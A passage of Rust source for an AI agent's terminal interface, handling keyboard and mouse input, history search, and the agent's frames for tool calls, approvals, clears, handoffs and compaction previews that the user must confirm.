        KeyCode::Char(_) => Outcome::Continue,
        _ => handle_plain_key(key, view),
    }
}

/// Routes a key with no Control held: text, movement, and the keys that send.
fn handle_plain_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    let alt = key.modifiers.contains(KeyModifiers::ALT);
    let shift = key.modifiers.contains(KeyModifiers::SHIFT);
    // Shift with a movement key selects rather than moves, which is the only way to select without a
    // mouse: the transcript has no cursor of its own, so a selection is what those keys move.
    if let Some(outcome) = handle_selection_key(key, view) {
        return outcome;
    }
    match key.code {
        // Shift+Enter reaches here only from a terminal that reports it as distinct from
        // Enter — see `TerminalGuard::enter`. Elsewhere it is the same byte, and a newline
        // in a prompt is not worth breaking the submit key for, so `Alt+Enter` and `Ctrl+J`
        // stay the spellings that always work.
        KeyCode::Enter if alt || shift => {
            view.input.insert('\n');
            Outcome::Continue
        }
        // A backslash before Enter breaks the line: the one spelling that needs no terminal
        // cooperation at all, which is what makes it worth having beside the ones that do.
        KeyCode::Enter if view.input.break_line_after_escape() => Outcome::Continue,
        // An empty composer is not an error; it just does nothing.
        KeyCode::Enter => view
            .input
            .submit()
            .map_or(Outcome::Continue, Outcome::Submit),
        // Word-wise movement, matching the marks the shell and every readline do, so that
        // `Alt+B` and then `Ctrl+W` delete the word the cursor just moved to. Alt is
        // deliberately not swallowed for other letters: on many terminals an Option/Alt
        // press arrives as `Alt+<letter>` on its way to producing a character, and eating
        // those would stop some keyboards typing at all.
        KeyCode::Char('b' | 'B') if alt => {
            view.input.move_word_left();
            Outcome::Continue
        }
        KeyCode::Char('f' | 'F') if alt => {
            view.input.move_word_right();
            Outcome::Continue
        }
        // `Alt+P` switches models, on the same rule as the two above: the key *code* is read,
        // so a terminal that reports the character its modifier state produced still reaches
        // this arm. The choice is not made here — which models exist is the agent's answer,
        // held by the view — so the key asks for the next one and the switch decides whether
        // there is one.
        KeyCode::Char('p' | 'P') if alt => Outcome::SetModel(None),
        // `Alt+T` asks for more thinking, and wraps round at the top: see `Outcome::CycleEffort`
        // for why this is a cycle rather than a toggle, and `ReasoningEffort::next` for the order.
        KeyCode::Char('t' | 'T') if alt => Outcome::CycleEffort,
        // `?` is the key list, and only on an empty prompt. The gate is the price of the
        // binding: a prompt may open with a question mark, and swallowing it would make this
        // interface unable to ask a question that starts with one. A reader who means to type
        // it types anything else first — a space, a word — and it is a `?` again.
        //
        // The key *code* is matched and the modifiers are not, which is what makes this work
        // at all: a terminal that reports modifiers sends `?` as `Char('?')` with Shift held,
        // and a binding that compared whole key events would fail for exactly the keys a
        // person tests by pressing them.
        KeyCode::Char('?') if view.input.is_empty() => {
            view.open_help();
            Outcome::Continue
        }
        KeyCode::Char(character) => {
            view.input.insert(character);
            Outcome::Continue
        }
        KeyCode::Backspace => {
            view.input.backspace();
            Outcome::Continue
        }
        KeyCode::Delete => {
            view.input.delete();
            Outcome::Continue
        }
        KeyCode::Left => {
            view.input.move_left();
            Outcome::Continue
        }
        KeyCode::Right => {
            view.input.move_right();
            Outcome::Continue
        }
        KeyCode::Home => {
            view.input.move_home();
            Outcome::Continue
        }
        KeyCode::End => {
            view.input.move_end();
            Outcome::Continue
        }
        KeyCode::Up => {
            // Inside a multi-line prompt an arrow moves between lines; only from the
            // top line does it browse history, which is what keeps the common
            // single-line case behaving exactly as it did.
            if !view.input.move_line_up() {
                view.input.history_previous();
            }
            Outcome::Continue
        }
        KeyCode::Down => {
            if !view.input.move_line_down() {
                view.input.history_next();
            }
            Outcome::Continue
        }
        KeyCode::PageUp => {
            // Back in time. The offset counts rows skipped from the top, so older content
            // is *less* offset — and this was the other way round, which is why Page-Up
            // did nothing at all from the bottom of a conversation.
            view.scroll(-PAGE_ROWS);
            Outcome::Continue
        }
        KeyCode::PageDown => {
            view.scroll(PAGE_ROWS);
            Outcome::Continue
        }
        // The same key as `Ctrl+C`, for the same reason: what a reader wants stopped is
        // whatever is happening now, and the key should not need reading the screen first.
        KeyCode::Esc => stop_or_cancel_or_quit(view),
        _ => Outcome::Continue,
    }
}

/// Routes a movement key with Shift held: it extends the selection rather than moving the caret.
///
/// `Some` when the key was one of them and `None` otherwise, so the caller's own arms still see every
/// other key: these *are* the movement keys, and Shift is the whole of what tells the two meanings
/// apart.
fn handle_selection_key(key: KeyEvent, view: &mut ViewState) -> Option<Outcome> {
    if !key.modifiers.contains(KeyModifiers::SHIFT) {
        return None;
    }
    match key.code {
        KeyCode::Up => view.extend_selection(-1),
        KeyCode::Down => view.extend_selection(1),
        KeyCode::PageUp => view.extend_selection(-PAGE_ROWS),
        KeyCode::PageDown => view.extend_selection(PAGE_ROWS),
        KeyCode::Home => view.select_line_edge(false),
        KeyCode::End => view.select_line_edge(true),
        _ => return None,
    }
    Some(Outcome::Continue)
}

/// Routes a mouse event.
///
/// The wheel is the whole of scrolling with the mouse, and it is not confined to the
/// transcript band: it is the one gesture for "move through the conversation", and
/// requiring the pointer to be over a particular area would make it fail exactly when a
/// reader reached for it without looking. A left click belongs to the composer and, failing
/// that, starts a selection — the transcript's own if the pointer is over the transcript, and
/// otherwise the screen's, so a dialogue or the composer can be copied from too.
fn handle_mouse(mouse: MouseEvent, view: &mut ViewState) {
    // A dialogue owns the caret: a click behind one must not move a caret the reader cannot
    // see. It does not own the highlight, though — the text of a dialogue is exactly the kind
    // of thing a reader wants out of this interface, so a press while one is up starts a
    // *screen* selection, which names the cells they can see rather than the transcript
    // underneath.
    let behind_a_dialogue = view.modal_open();
    match mouse.kind {
        MouseEventKind::ScrollUp if behind_a_dialogue => {
            scroll_modal_pointer(-MOUSE_SCROLL_ROWS, view);
        }
        MouseEventKind::ScrollDown if behind_a_dialogue => {
            scroll_modal_pointer(MOUSE_SCROLL_ROWS, view);
        }
        MouseEventKind::ScrollUp => view.scroll(-MOUSE_SCROLL_ROWS),
        MouseEventKind::ScrollDown => view.scroll(MOUSE_SCROLL_ROWS),
        MouseEventKind::Down(MouseButton::Left) => {
            if behind_a_dialogue {
                let _ = view.begin_screen_selection(mouse.column, mouse.row);
            } else if view.place_caret(mouse.column, mouse.row) {
                // A click in the composer is a caret, and it takes any selection off.
                view.clear_selection();
            } else if !view.over_composer(mouse.column, mouse.row)
                && !view.begin_selection(mouse.column, mouse.row)
            {
                // Not over the transcript or the composer: the title, the queue above the
                // composer, the status line. The press still means the text it landed on.
                let _ = view.begin_screen_selection(mouse.column, mouse.row);
            }
        }
        // A drag extends the selection it started, and finishes it when the button comes up. Both are
        // reported as their own events because a terminal does not send a release for every pixel: the
        // drags are what draw the box, and the release is what says the reader has stopped.
        MouseEventKind::Drag(MouseButton::Left) => view.drag_selection(mouse.column, mouse.row),
        MouseEventKind::Up(MouseButton::Left) => view.finish_selection(),
        // Scrolling sideways and every other button are not things this interface has
        // anywhere to put. Ignoring them is deliberate rather than an oversight.
        _ => {}
    }
}

/// The wheel reads the visible modal rather than moving a transcript hidden behind it.
fn scroll_modal_pointer(rows: i32, view: &mut ViewState) {
    match view.active_modal() {
        Some(Modal::Help) => view.scroll_help(rows),
        Some(Modal::Context) => {
            if let Some(state) = &mut view.context_dialog {
                let next = i32::from(state.scroll).saturating_add(rows).max(0);
                state.scroll = u16::try_from(next).unwrap_or(u16::MAX);
            }
        }
        Some(Modal::KeyEntry) | None => {}
        Some(_) => view.scroll_dialog(rows),
    }
}

/// Stops the turn that is running, or cancels the prompt, or leaves.
///
/// Three meanings on one key, in the order a reader means them. A turn in flight is what
/// the key stops first, because that is the thing happening now and the thing a reader
/// pressing "stop" is looking at — and stopping it is a request to the agent rather than a
/// keystroke, since the turn belongs to the session and not to this terminal. With nothing
/// running the key reaches the prompt, and only an empty prompt leaves, which is what keeps
/// a key meaning "stop" from throwing away what somebody spent a minute writing.
fn stop_or_cancel_or_quit(view: &mut ViewState) -> Outcome {
    // A selection is what the key means first: it is the thing the reader put on screen, dropping it
    // costs nothing, and the alternative is that `Esc` — which they may press to *dismiss* the
    // highlight — stops a turn instead.
    if view.has_selection() {
        view.clear_selection();
        return Outcome::Continue;
    }
    // A clear waiting on the turn it stopped: `Esc` abandons the clear and leaves the conversation
    // attached. The turn still stops, because it was already asked to; nothing new is created.
    if view.clearing.is_some() {
        view.clearing = None;
        view.status = String::from("clear abandoned; the conversation stays attached");
        return Outcome::Continue;
    }
    // A draft the agent is running stops the way a turn does: its answer is the refusal that
    // says it was interrupted, which also ends the wait.
    if view.busy || view.drafting {
        return Outcome::Interrupt;
    }
    if view.input.is_empty() {
        return Outcome::Quit;
    }
    view.input.clear();
    Outcome::Continue
}

/// Routes a key while a reverse history search is running.
///
/// Every binding here is about the search rather than about the prompt, because the
/// composer is showing a match: editing keys that reached the text would be editing
/// history, which is not what a reader searching it is doing.
fn handle_search_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    let control = key.modifiers.contains(KeyModifiers::CONTROL);
    let alt = key.modifiers.contains(KeyModifiers::ALT);
    match key.code {
        // Enter takes the match and sends it. A search that has found the prompt you were
        // looking for has done its job, and the thing you want next is to run it.
        KeyCode::Enter => {
            view.input.search_accept();
            view.input
                .submit()
                .map_or(Outcome::Continue, Outcome::Submit)
        }
        // Tab and Esc take the match and leave it in the composer to be edited, which is
        // the other half of the same idea.
        KeyCode::Tab | KeyCode::Esc => {
            view.input.search_accept();
            Outcome::Continue
        }
        // Repeated `Ctrl+R` walks further back through the matches.
        KeyCode::Char('r' | 'R') if control => {
            view.input.search_older();
            Outcome::Continue
        }
        // `Ctrl+C` used to abandon the search here. It cannot: it is the copy key wherever the
        // reader is, and a search is no exception. Abandoning and getting the draft back is
        // what `Backspace` past the start of the query already does, and `Esc` or `Tab` takes
        // the match into the composer instead.
        KeyCode::Char(character) if !control && !alt => {
            view.input.search_push(character);
            Outcome::Continue
        }
        KeyCode::Backspace => {
            // Backspace with an empty query leaves the search rather than deleting
            // nothing for ever, which is what makes the key safe to lean on.
            if !view.input.search_backspace() {
                view.input.search_cancel();
            }
            Outcome::Continue
        }
        _ => Outcome::Continue,
    }
}

/// What to tell the reader when a turn stopped without finishing, if it did.
///
/// The wording lives in [`crate::notice`], with the replay path's, because the two render the
/// same fact: a live turn learns it from the ending frame and a recorded one from the log, and
/// when those were two renderers the recorded one said nothing at all.
fn stopping_notice(reason: &TurnEnd, step: u32) -> Option<String> {
    notice::stopping(&Ending::from(reason), step)
}

/// Applies one frame from the agent to the view, as it arrived live.
fn apply(frame: Frame, view: &mut ViewState) {
    apply_from(frame, view, Arrival::Live);
}

/// How a frame reached the view: on its own, or inside the backlog an attachment was caught up
/// with.
///
/// The difference matters only to a frame with a stream position. A live one has to be newer
/// than everything the attachment accounted for; one inside the backlog *is* part of what the
/// attachment accounted for, so it is applied as the snapshot it belongs to.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum Arrival {
    /// On its own, after the attachment.
    Live,
    /// Inside the attachment's backlog.
    Backlog,
}

/// Applies one frame from the agent to the view.
// One flat match over the frame vocabulary is the whole vocabulary in one place, and it is
// exhaustive on purpose so a new frame cannot be silently ignored; the length is the
// protocol's, and splitting the match would hide exactly what the exhaustiveness is for.
#[allow(clippy::too_many_lines)]
fn apply_from(frame: Frame, view: &mut ViewState, arrival: Arrival) {
    match frame {
        Frame::Backlog { stream, segments } => apply_backlog(&stream, segments, view),
        Frame::ContextStatus { envelope, payload } => {
            apply_context_status(&envelope, &payload, arrival, view);
        }
        Frame::ContextDecision { envelope, payload } => {
            apply_context_decision(&envelope, &payload, arrival, view);
        }
        Frame::Checkpoint { envelope, payload } => {
            apply_checkpoint(&envelope, &payload, arrival, view);
        }
        Frame::Text { delta } => {
            view.transcript
                .append_stream(Role::Assistant, &delta, false);
            view.follow();
        }
        Frame::Reasoning { delta } => {
            view.transcript
                .append_stream(Role::Reasoning, &delta, false);
            view.follow();
        }
        Frame::User { text } => {
            // Somebody else's prompt in a session this interface is watching: the reader
            // needs to see the question before the answer.
            view.transcript.push(Entry::prose(Role::User, text));
            view.begin_turn(1);
            // Somebody else's prompt is not a reason to drag a reader who is looking
            // further up: they are reading, and this is not their action.
            view.follow();
        }
        Frame::Step { step } => view.begin_turn(step),
        Frame::Elided {
            dropped_messages,
            dropped_turns,
        } => apply_elided(dropped_messages, dropped_turns, view),
        Frame::Goal { goal } => apply_goal(goal, view),
        Frame::Approval {
            call_id,
            tool,
            reason,
        } => apply_approval(call_id, tool, reason, view),
        Frame::ApprovalChanged { state } => {
            // The agent is the authority on the state, so this is applied even to the client
            // that just changed it: two views of one session agree, and a state chosen at
            // startup is drawn without the reader pressing anything.
            view.approval = view_policy(state);
        }
        Frame::ApprovedToolsChanged { tools } => apply_approved_tools(tools, view),
        Frame::EffortChanged { state } => {
            // Applied even to the client that asked, for the same reason the model is: the agent
            // is what fills an unset effort in, and it is the authority on what the next request
            // carries.
            view.effort = Some(view_effort(state).as_str().to_owned());
        }
        Frame::ModelChanged { model } => apply_model_changed(model, view),
        Frame::ProviderChanged {
            provider,
            plan,
            models,
            model_efforts,
            // Named so that the frame's fields are all accounted for, and unread because this
            // interface draws nothing from it: a pasted image is a path the model is asked to read,
            // and `read_image` is what refuses it for a model that cannot. The field is for a client
            // that warns before the paste; this one does not.
            model_inputs: _,
            allow_custom_models,
        } => apply_provider_changed(
            &provider,
            &plan,
            &models,
            &model_efforts,
            allow_custom_models,
            view,
        ),
        Frame::NoCredential {
            provider,
            plan,
            env,
        } => apply_no_credential(&provider, plan.as_deref(), &env, view),
        Frame::AuthPrompt {
            provider,
            plan,
            url,
            code,
        } => apply_auth_prompt(&provider, plan.as_deref(), &url, &code, view),
        Frame::Tool {
            call_id,
            name,
            arguments,
        } => apply_tool(name, arguments, call_id, view),
        Frame::ToolDone {
            call_id,
            name,
            error,
        } => apply_tool_done(name, error, call_id, view),
        Frame::Usage {
            tokens,
            completion_tokens,
            cache_hit_tokens,
            cache_miss_tokens,
            duration_ms,
            reasoning_tokens,
            head_ms,
            ttft_ms,
            decode_ms,
        } => {
            view.add_tokens(tokens);
            // The frame's counters are the agent's; the shape the interface reckons in is its
            // own, because the agent's vocabulary is about a request and this one is about a
            // rate. Converting here keeps `stats` free of the link's types and the wire free
            // of the interface's.
            view.stats.record(Generation {
                completion_tokens: u64::from(completion_tokens),
                reasoning_tokens: u64::from(reasoning_tokens),
                cache_hit_tokens: u64::from(cache_hit_tokens),
                cache_miss_tokens: u64::from(cache_miss_tokens),
                head_ms,
                ttft_ms,
                decode_ms,
                duration_ms,
            });
        }
        Frame::Done { answer, reason } => apply_done(&answer, &reason, view),
        Frame::Failed { message } => apply_failed(message, view),
        Frame::Refused { message, code } => apply_refused(message, code.as_deref(), view),
        Frame::HandoffDraft { draft_id, text } => apply_handoff_draft(draft_id, text, view),
        Frame::CompactDraft {
            draft_id,
            text,
            dropped_turns,
            usage,
            boundary_event_count,
        } => apply_compact_draft(
            draft_id,
            text,
            (dropped_turns, boundary_event_count),
            usage,
            view,
        ),
        Frame::Seeded {
            text,
            source_session_id,
            source_event_count: _,
            name,
            back_link_recorded,
        } => apply_seeded(
            text,
            &source_session_id,
            name.as_deref(),
            back_link_recorded,
            view,
        ),
        Frame::Compacted {
            boundary_event_count,
            summary,
        } => apply_compacted(boundary_event_count, summary, view),
        // Frames that describe the connection rather than the conversation: the handshake,
        // the attachment, a listing, a status, and the goodbye. The interface learned what it
        // needed from the first two before it drew anything, and a `Bye` is the transport's
        // business rather than the transcript's.
        //
        // The attachment's stream position is not read here either: the interface took it from
        // the attachment before the first frame was drawn, and a second attachment on a live
        // connection is the client half's business, not the transcript's.
        Frame::Attached { session, stream } => apply_attached(&session, &stream, view),
        Frame::Ready(_) | Frame::Sessions { .. } | Frame::Status(_) | Frame::Bye => {}
    }
}

/// A request failed, or a turn did: whatever was waiting on an answer is over.
///
/// A switch of conversation is answered by an attachment, and an agent that could not open the new
/// session answers with this frame instead; left pending, the switch would hold the queue for ever.
/// A failure that arrives while a turn is on screen is that turn's ending rather than the switch's
/// answer — the switch was asked for when nothing was running — so only an idle one ends it.
///
/// The agent lets go of the conversation a connection was following before it opens the next one,
/// so a switch that failed leaves the connection following nothing. That is the end of this
/// interface rather than a state to sit in: the view records why in [`ViewState::ended`], with
/// the agent's reason and how to get back, and the event loop leaves with it as its error, so the
/// process exits non-zero and says so on stderr. The agent itself keeps serving: the failure is
/// this connection's, and the other sessions it holds have turns of their own.
fn apply_failed(message: String, view: &mut ViewState) {
    let switch_failed = view.switch.is_some() && !view.busy;
    if switch_failed {
        view.ended = view
            .switch
            .as_ref()
            .map(|switch| format!("{message}; {}", switch_failure_notice(switch)));
    }
    view.drafting = false;
    view.context_asked = false;
    view.context_change_asked = None;
    view.context_reset_asked = false;
    view.context_dialog = None;
    // A failure ends whatever was in front of the reader, including an authorization prompt:
    // its refusal is the answer the prompt was waiting for.
    view.close_auth();
    view.transcript.push(Entry::notice(message));
    if switch_failed {
        view.switch = None;
    }
    closed(view);
    if switch_failed {
        view.status = resting_status(view);
    }
}

/// What a reader is told, on the way out, when the agent could not attach the conversation a
/// switch asked for.
fn switch_failure_notice(switch: &crate::maintenance::Switch) -> String {
    match switch {
        crate::maintenance::Switch::Clear { old_id, .. } => format!(
            "the new conversation was not started, and this connection no longer follows \
             {old_id}; open it again with `nanus tui --resume {old_id}`"
        ),
        crate::maintenance::Switch::Handoff { .. } => String::from(
            "the handed-off session was created but could not be attached, and this connection \
             follows nothing; `nanus sessions` lists it",
        ),
    }
}

/// Tells the source which session an attachment put the connection in, so what it reports follows
/// the reader.
fn follow_attachment(source: &mut dyn SessionSource, frame: &Frame) {
    if let Frame::Attached { session, .. } = frame {
        source.attached_to(session);
    }
}

/// Says, and answers `true`, when a session control cannot start because another is pending.
///
/// A second control started while a switch waits for its attachment would replace the switch the
/// view is waiting on, so the attachment that arrives would be taken for the wrong one; and one
/// started while a draft runs would be refused by the agent, which holds the session for the draft.
fn refused_while_switching(what: &str, view: &mut ViewState) -> bool {
    if !view.switching() {
        return false;
    }
    let pending = if view.drafting {
        "a draft is running"
    } else {
        "the conversation is changing"
    };
    view.transcript.push(Entry::notice(format!(
        "{pending}; {what} can be asked for once it has finished"
    )));
    view.follow();
    true
}

/// Opens the `/clear` warning for the attached conversation, which names what a clear stops.
fn open_clear_dialog(source: &dyn SessionSource, view: &mut ViewState) {
    if refused_while_switching("a clear", view) {
        return;
    }
    let old_id = view
        .attached_id
        .clone()
        .unwrap_or_else(|| source.session().id().as_str().to_owned());
    view.clear_dialog = Some(crate::maintenance::ClearDialog {
        old_id,
        name: source.name().map(str::to_owned),
        busy: view.busy,
    });
    view.unsettle_confirmation();
    view.status = String::from("clear this conversation? y confirms · Esc keeps it");
}

/// Confirmed `/clear`: a running turn is stopped first and waited for; an idle conversation is left
/// at once.
fn ask_clear(
    old_id: String,
    name: Option<String>,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    let switch = crate::maintenance::Switch::Clear { old_id, name };
    if view.busy {
        view.clearing = Some(switch);
        view.status = String::from("stopping the turn before the clear · Esc abandons the clear");
        source.interrupt();
        return;
    }
    begin_new_conversation(switch, source, view);
}

/// Asks for the new conversation, remembering the switch the attachment that answers it completes.
///
/// A clear discards the prompts queued behind the turn it stopped, and says how many: they were
/// typed for the conversation being left, and sending them would make the clean session's first
/// turn something the reader wrote for another one. They are not kept for later either, because
/// a prompt held across a clear has lost the context it was written in.
fn begin_new_conversation(
    switch: crate::maintenance::Switch,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    drop_queued(view);
    view.switch = Some(switch);
    view.status = String::from("starting a new conversation");
    source.new_session();
}

/// Discards the prompts queued for the conversation being left, and says how many.
///
/// Shared by a clear and a committed handoff, because a handoff clears as a clear does: either
/// way the prompts were written for the conversation being left.
fn drop_queued(view: &mut ViewState) {
    let mut dropped = 0_usize;
    while view.take_queued().is_some() {
        dropped = dropped.saturating_add(1);
    }
    assert!(!view.has_queued(), "every queued prompt was discarded");
    if dropped > 0 {
        let noun = if dropped == 1 { "prompt" } else { "prompts" };
        view.transcript.push(Entry::notice(format!(
            "{dropped} queued {noun} for the conversation being left were not sent"
        )));
        view.follow();
    }
}

/// The outcomes that change which conversation the interface is in, or commit a draft the agent
/// made.
///
/// The event loop hands them here so its own match stays one arm each for the rest of the keys.
fn session_outcome(outcome: Outcome, source: &mut dyn SessionSource, view: &mut ViewState) {
    match outcome {
        Outcome::ClearSession { old_id, name } => ask_clear(old_id, name, source, view),
        Outcome::CommitHandoff { draft_id, name } => commit_handoff(&draft_id, name, source, view),
        Outcome::CommitCompact(draft_id) => commit_compact(&draft_id, source, view),
        _ => {}
    }
}

/// Asks for the new conversation once a clear that waited on a turn finds the turn has ended.
fn finish_clear(source: &mut dyn SessionSource, view: &mut ViewState) {
    if view.busy {
        return;
    }
    let Some(switch) = view.clearing.take() else {
        return;
    };
    begin_new_conversation(switch, source, view);
}

/// Asks the agent to draft a handoff. A turn running in the session is said, not sent.
fn start_handoff(name: Option<String>, source: &mut dyn SessionSource, view: &mut ViewState) {
    if refused_while_switching("a handoff", view) {
        return;
    }
    if view.busy {
        view.transcript.push(Entry::notice(String::from(
            "a turn is running; a handoff can be drafted when it is idle",
        )));
        view.follow();
        return;
    }
    view.handoff_name.clone_from(&name);
    view.drafting = true;
    view.status =
        String::from("drafting a handoff; Esc stops it, or the agent answers with a preview");
    source.handoff_draft(name);
}

/// Asks the agent to draft a compaction. A turn running in the session is said, not sent.
fn start_compact(source: &mut dyn SessionSource, view: &mut ViewState) {
    if refused_while_switching("a compaction", view) {
        return;
    }
    if view.busy {
        view.transcript.push(Entry::notice(String::from(
            "a turn is running; a compaction can be drafted when it is idle",
        )));
        view.follow();
        return;
    }
    view.drafting = true;
    view.status =
        String::from("drafting a compaction; Esc stops it, or the agent answers with a preview");
    source.compact_draft();
}

/// Confirmed handoff: the commit is sent, and the attachment that follows is the new session's.
fn commit_handoff(
    draft_id: &str,
    name: Option<String>,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    drop_queued(view);
    view.switch = Some(crate::maintenance::Switch::Handoff { name });
    view.status = String::from("creating the new session");
    source.handoff_commit(draft_id);
}

/// Confirmed compaction: the agent cuts the session and tells every viewer.
fn commit_compact(draft_id: &str, source: &mut dyn SessionSource, view: &mut ViewState) {
    view.status = String::from("compacting the session");
    source.compact_commit(draft_id);
}

/// The attachment a clear or a handoff asked for: a new transcript, following the new session's
/// stream.
///
/// Only an attachment the interface asked for is applied; a stray one is only a debug line, because
/// the stream position it carries belongs to a session this interface did not choose to join.
fn apply_attached(session: &SessionInfo, stream: &StreamMark, view: &mut ViewState) {
    // A draft of the conversation being left is the agent's to drop, and it sends no answer.
    view.drafting = false;
    let Some(switch) = view.switch.clone() else {
        tracing::debug!("an attachment arrived that the interface did not ask for");
        return;
    };
    view.transcript.clear();
    // The agent's standing approvals are not the session's, but the notice that told the reader
    // about them was in the transcript just cleared. Forgetting the set means the copy the agent
    // repeats on this attachment is drawn again, so the new conversation says what is in force.
    view.approved_tools.clear();
    view.clear_selection();
    view.stream = StreamCursor::attached(
        stream.stream_epoch.clone(),
        stream.stream_watermark,
        stream.frontier.event_count,
    );
    view.attached_id = Some(session.session.clone());
    joined_session(session, &switch, view);
    if let crate::maintenance::Switch::Clear { old_id, name } = switch {
        // A clear is complete at its attachment. A handoff stays pending until its seed arrives,
        // which is the frame that says what the new session holds.
        view.switch = None;
        view.transcript
            .push(Entry::notice(crate::maintenance::left_behind_notice(
                &old_id,
                name.as_deref(),
            )));
        view.status = resting_status(view);
    }
    view.follow();
    view.scroll_to_bottom();
}

/// Forgets what the view knew about the conversation it left, and says what it knows of the new
/// one.
///
/// The title, the token count, the context mode and the goal and decisions already drawn are facts
/// about one session, read when the interface opened it. The agent sends no context status on an
/// attachment, so left alone they would describe the old conversation under the new one's
/// transcript. A handoff's session is managed by construction; a clear's is whatever the agent
/// starts a new session as, which the interface asks about (see [`receive`]) and until then
/// assumes is the default, legacy.
fn joined_session(
    session: &SessionInfo,
    switch: &crate::maintenance::Switch,
    view: &mut ViewState,
) {
    view.label = Some(
        session
            .name
            .clone()
            .unwrap_or_else(|| short_id(&session.session)),
    );
    view.tokens_used = 0;
    view.goal_shown = None;
    view.context_shown = None;
    view.decisions_shown.clear();
    view.context_mode = match switch {
        crate::maintenance::Switch::Handoff { .. } => {
            nanus_domain::context::managed::ContextMode::Managed
        }
        crate::maintenance::Switch::Clear { .. } => {
            nanus_domain::context::managed::ContextMode::Legacy
        }
    };
}

/// Applies one frame from the agent, and follows the attachment a clear or a handoff asked for.
///
/// The source is told about an attachment only when the view takes it as the one it asked for, so
/// what the exit summary reads and what the screen shows are always the same conversation. After a
/// clear's attachment the agent is asked for the new session's context status, because whether a
/// new session is managed is the agent's configuration and not something the interface knows.
fn receive(frame: Frame, source: &mut dyn SessionSource, view: &mut ViewState) {
    let switch = match frame {
        Frame::Attached { .. } => view.switch.clone(),
        _ => None,
    };
    if switch.is_some() {
        follow_attachment(source, &frame);
    }
    apply(frame, view);
    if matches!(switch, Some(crate::maintenance::Switch::Clear { .. })) {
        request_context(ContextAction::Status, source, view);
    }
}

/// Applies a frame and every frame already waiting behind it, following the newest output once.
///
/// The burst is drawn once, so it is followed once: each streamed fragment asks the view to
/// follow, and finding the bottom means laying out the text that just grew. Asked per frame,
/// a burst of a few hundred fragments laid the same answer out a few hundred times for a
/// screen nobody saw in between.
fn receive_burst(
    first: Frame,
    frames: &mut mpsc::Receiver<Frame>,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    view.begin_burst();
    receive(first, source, view);
    drain_received(frames, source, view);
    view.end_burst();
}

/// Applies every frame already waiting, as [`receive`] applies one.
fn drain_received(
    frames: &mut mpsc::Receiver<Frame>,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    while let Ok(frame) = frames.try_recv() {
        receive(frame, source, view);
    }
}

/// The seed of a session a handoff started: its document, and what the handoff did not manage to
/// write.
fn apply_seeded(
    text: String,
    source: &str,
    name: Option<&str>,
    back_link_recorded: bool,
    view: &mut ViewState,
) {
    // The agent sends the seed on every attachment, and a resumed session's transcript was
    // replayed from a log that already opens with it: the block is drawn once, whichever came
    // first. After a handoff's attachment the transcript was emptied, so it is drawn then.
    let drawn = view.transcript.entries().iter().any(|entry| {
        matches!(entry.kind(), crate::transcript::EntryKind::Seed { source: shown }
            if shown == source)
    });
    if !drawn {
        view.transcript.push(Entry::seed(source, text));
    }
    if !back_link_recorded {
        view.transcript.push(Entry::notice(format!(
            "this session was started from {source}, but {source} does not record the handoff"
        )));
    }
    if let Some(crate::maintenance::Switch::Handoff { name: Some(asked) }) = view.switch.take()
        && name != Some(asked.as_str())
    {
        let holds = name.map_or_else(
            || String::from("no name"),
            |name| format!("the name {name:?}"),
        );
        view.transcript.push(Entry::notice(format!(
            "the session was created but not named {asked:?}; it holds {holds}"
        )));
    }
    view.follow();
}

/// A handoff draft is ready: it is previewed, and nothing is created until the human commits it.
fn apply_handoff_draft(draft_id: String, text: String, view: &mut ViewState) {
    view.drafting = false;
    let name = view.handoff_name.take();
    view.preview = Some(crate::maintenance::Preview::Handoff {
        draft_id,
        text,
        name,
    });
    view.unsettle_confirmation();
    view.status = String::from("a handoff is drafted · y starts the new session, Esc cancels");
}

/// A compaction draft is ready: it is previewed, and nothing is cut until the human commits it.
fn apply_compact_draft(
    draft_id: String,
    text: String,
    (dropped_turns, boundary_event_count): (u32, u64),
    usage: Option<nanus_link::protocol::DraftUsage>,
    view: &mut ViewState,
) {
    view.drafting = false;
    view.preview = Some(crate::maintenance::Preview::Compact {
        draft_id,
        text,
        dropped_turns,
        boundary_event_count,
        usage: usage.map(|usage| crate::maintenance::UsageFigures {
            prompt_tokens: usage.prompt_tokens,
            completion_tokens: usage.completion_tokens,
            reasoning_tokens: usage.reasoning_tokens,
            cache_hit_tokens: usage.cache_hit_tokens,
            cache_miss_tokens: usage.cache_miss_tokens,
        }),
    });
    view.unsettle_confirmation();
    view.status = String::from("a compaction is drafted · y compacts the session, Esc cancels");
}

/// A cut was committed, here or by another viewer: the divider goes where the earlier conversation
/// ends.
fn apply_compacted(boundary: u64, summary: String, view: &mut ViewState) {
    view.transcript.push(Entry::cut(boundary, summary));
    view.status = String::from("the session was compacted");
    view.follow();
}

/// Holds a key that reached a confirmation dialog before it settled, and says so.
///
/// `Esc` is never held: it only cancels, and a cancel needs no protecting from. Every other key is
/// held until the dialog has sat before a quiet keyboard — see
/// [`ViewState::confirmation_takes_keys`] — and a key that means nothing to the dialog starts the
/// quiet again, because it shows the reader is typing rather than answering.
fn hold_confirmation_key(key: KeyEvent, view: &mut ViewState) -> bool {
    if key.code == KeyCode::Esc || view.confirmation_takes_keys() {
        return false;
    }
    view.status = format!(
        "{} · pause, then answer the dialog",
        crate::view::HELD_KEY_NOTICE
    );
    true
}

/// Routes a key while a handoff or compaction preview is up: `y` commits the draft, `Esc` drops it,
/// and nothing else answers it, so a reader cannot commit by accident. Nothing but `Esc` is taken
/// until the preview has settled, as an approval's answers are not.
fn handle_preview_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    if hold_confirmation_key(key, view) {
        return Outcome::Continue;
    }
    match key.code {
        KeyCode::Char('y' | 'Y') => match view.preview.take() {
            Some(crate::maintenance::Preview::Handoff { draft_id, name, .. }) => {
                Outcome::CommitHandoff { draft_id, name }
            }
            Some(crate::maintenance::Preview::Compact { draft_id, .. }) => {
                Outcome::CommitCompact(draft_id)
            }
            None => Outcome::Continue,
        },
        KeyCode::Esc | KeyCode::Char('n' | 'N') => {
            view.preview = None;
            view.status = resting_status(view);
            Outcome::Continue
        }
        _ => {
            view.unsettle_confirmation();
            Outcome::Continue
        }
    }
}

